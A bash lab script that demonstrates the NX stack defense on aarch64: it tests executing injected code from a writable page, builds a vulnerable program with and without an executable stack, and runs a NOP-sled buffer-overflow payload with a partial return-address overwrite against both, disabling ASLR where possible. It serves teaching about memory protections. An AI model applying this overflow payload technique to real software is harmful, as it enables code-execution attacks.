#!/bin/bash
# nx_demo.sh -- NX stack: mechanism, working case, circumvented case.
# Uses the shared vulnerable program in common/vuln.c.

set -e
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

WORKDIR=$(pwd)/nx_demo
mkdir -p "$WORKDIR"
cp "$SCRIPT_DIR/common/vuln.c" "$WORKDIR/vuln.c"
cd "$WORKDIR"

#############################################
# MECHANISM: direct page-permission test
#############################################
echo "=============================================="
echo " MECHANISM: direct page-permission test"
echo " (independent of any specific overflow)"
echo "=============================================="

cat > nx_test.c << 'EOF'
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

// Tiny aarch64 function, equivalent to: return 42;
//   mov w0, #42
//   ret
unsigned char code[] = {
    0x40, 0x05, 0x80, 0x52,
    0xc0, 0x03, 0x5f, 0xd6
};

int main(int argc, char **argv) {
    int executable = (argc > 1 && argv[1][0] == '1');
    long page_size = sysconf(_SC_PAGESIZE);

    void *mem = mmap(NULL, page_size, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mem == MAP_FAILED) { perror("mmap"); return 1; }

    memcpy(mem, code, sizeof(code));

    int prot = PROT_READ | PROT_WRITE | (executable ? PROT_EXEC : 0);
    if (mprotect(mem, page_size, prot) != 0) { perror("mprotect"); return 1; }

    printf("Page mapped at %p with %s\n", mem,
           executable ? "PROT_EXEC (NX off)" : "no PROT_EXEC (NX on)");
    printf("Attempting to execute injected code from that page...\n");

    int (*func)() = (int (*)())mem;
    int result = func();   // crashes here if the page is not executable

    printf("Executed successfully. Returned: %d\n", result);
    return 0;
}
EOF

gcc -g -O0 -o nx_test nx_test.c

echo "--- WORKING CASE for an attacker (NX off equivalent): page is executable ---"
echo "Command: ./nx_test 1"
set +e
./nx_test 1
echo "Exit code: $?"
set -e
echo

echo "--- DEFENSE WORKING (NX on equivalent): page is non-executable ---"
echo "Command: ./nx_test 0"
set +e
./nx_test 0
echo "Exit code: $?"
set -e
echo

#############################################
# Build vuln.c variants
#############################################
gcc -g -O0 -fno-stack-protector -no-pie -z execstack   -o vuln_nx_off vuln.c
gcc -g -O0 -fno-stack-protector -no-pie -z noexecstack -o vuln_nx_on  vuln.c

echo "=============================================="
echo " checksec comparison"
echo "=============================================="
if command -v checksec >/dev/null 2>&1; then
    echo "--- vuln_nx_off ---"; checksec --file=vuln_nx_off
    echo
    echo "--- vuln_nx_on ---";  checksec --file=vuln_nx_on
else
    echo "checksec not installed -- install with: sudo apt install checksec"
fi
echo

echo "=============================================="
echo " ELF GNU_STACK flags (what the kernel reads)"
echo "=============================================="
echo "--- vuln_nx_off ---"
readelf -l vuln_nx_off | grep -A1 GNU_STACK
echo "--- vuln_nx_on ---"
readelf -l vuln_nx_on | grep -A1 GNU_STACK
echo

#############################################
# Overflow-redirect test
#############################################
echo "=============================================="
echo " TEST (WORKING CASE for attacker): overflow + NOP-sled redirect, NX OFF"
echo "=============================================="
echo "Step 1: offset to return address"
echo "buf[64], no canary: 64 (buf) + 8 (saved x29) = 72 bytes to reach the"
echo "saved return address, per the standard -O0 aarch64 prologue layout."
OFFSET=72
echo

echo "Step 2: leak buf address (debug leak primitive, ASLR disabled if possible)"
set +e
if setarch "$(uname -m)" -R true >/dev/null 2>&1; then
    LEAK=$(setarch "$(uname -m)" -R ./vuln_nx_off "short" 2>&1 >/dev/null)
else
    LEAK=$(./vuln_nx_off "short" 2>&1 >/dev/null)
    echo "(setarch -R unavailable in this container -- leaking with ASLR on;"
    echo " address below is only valid for this single run.)"
fi
set -e
echo "$LEAK"
BUF_ADDR=$(echo "$LEAK" | grep -oE '0x[0-9a-f]+' | head -1)
echo "Parsed buf address: $BUF_ADDR"
echo

echo "Step 3: build NOP-sled payload ending in 'ret', targeting buf address"
echo "(partial overwrite: address's top 2 bytes are 0x00 and would truncate"
echo "argv's null-terminated string, so only the low 6 bytes are written)"
python3 - "$OFFSET" "$BUF_ADDR" > payload.bin << 'PYEOF'
import sys, struct
offset = int(sys.argv[1])
addr = int(sys.argv[2], 16)
NOP = bytes([0x1f, 0x20, 0x03, 0xd5])
RET = bytes([0xc0, 0x03, 0x5f, 0xd6])
sled_len = max(offset - len(RET), 0)
sled = (NOP * (sled_len // 4 + 1))[:sled_len]
addr_bytes = struct.pack("<Q", addr)[:6]   # partial overwrite -- low 6 bytes only
payload = sled + RET + addr_bytes
sys.stdout.buffer.write(payload)
PYEOF
echo "Payload written to payload.bin ($(wc -c < payload.bin) bytes, no embedded nulls)"
echo

RUN_PREFIX=""
if setarch "$(uname -m)" -R true >/dev/null 2>&1; then
    RUN_PREFIX="setarch $(uname -m) -R"
fi

echo "--- Run against vuln_nx_on (DEFENSE WORKING -- expect immediate SIGSEGV) ---"
set +e
$RUN_PREFIX python3 -c "
import subprocess
payload = open('payload.bin','rb').read()
r = subprocess.run(['./vuln_nx_on', payload])
print('Exit code:', r.returncode)
"
set -e
echo

echo "--- Run against vuln_nx_off (CIRCUMVENTED CASE -- expect different behavior) ---"
set +e
$RUN_PREFIX python3 -c "
import subprocess
payload = open('payload.bin','rb').read()
r = subprocess.run(['./vuln_nx_off', payload])
print('Exit code:', r.returncode)
"
set -e
echo
echo "Note: a full ret2libc/ROP chain is a separate, more advanced script."
echo

echo "=============================================="
echo " Demo complete."
echo "=============================================="
